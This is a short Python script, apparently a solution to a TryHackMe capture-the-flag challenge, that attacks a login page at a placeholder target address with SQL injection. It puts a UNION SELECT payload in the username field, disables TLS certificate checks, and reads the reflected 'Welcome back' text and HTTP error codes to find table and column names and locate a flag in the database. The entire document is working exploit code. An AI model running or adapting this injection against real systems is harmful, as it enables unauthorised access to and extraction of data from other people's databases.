import urllib.request,urllib.parse,ssl,re,http.cookiejar
U="https://<TARGET_IP>"
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
def g(expr):
    cj=http.cookiejar.CookieJar()
    op=urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx),urllib.request.HTTPCookieProcessor(cj))
    user="' UNION SELECT 1,2,(%s),4,5-- -"%expr
    try:
        op.open(U+"/login.php",urllib.parse.urlencode({"username":user,"password":"x"}).encode(),timeout=20)
        h=op.open(U+"/dashboard.php",timeout=20).read().decode(errors="replace")
        m=re.search(r"Welcome back,\s*([^<]*)",h); v=(m.group(1).strip() if m else "")
        return "OK:%s"%v
    except urllib.error.HTTPError as e: return "H%d"%e.code
    except Exception: return "ERR"
THM="0x25544d48257b25"  # %THM{%
tables=["documents","announcements","tickets","users"]
cols=["title","name","content","body","description","value","data","notes","message","summary","details","tags","filename","category","author","text","comment","subject","label","meta","config"]
for t in tables:
    for c in cols:
        r=g("SELECT 1 FROM %s WHERE %s LIKE %s LIMIT 1"%(t,c,THM))
        if r=="OK:1": print("FLAG LOCATION:",t,c,"=>",r)
        elif r.startswith("OK"): pass  # col exists, no match
        # H500 = col missing; skip silently
print("done scan")
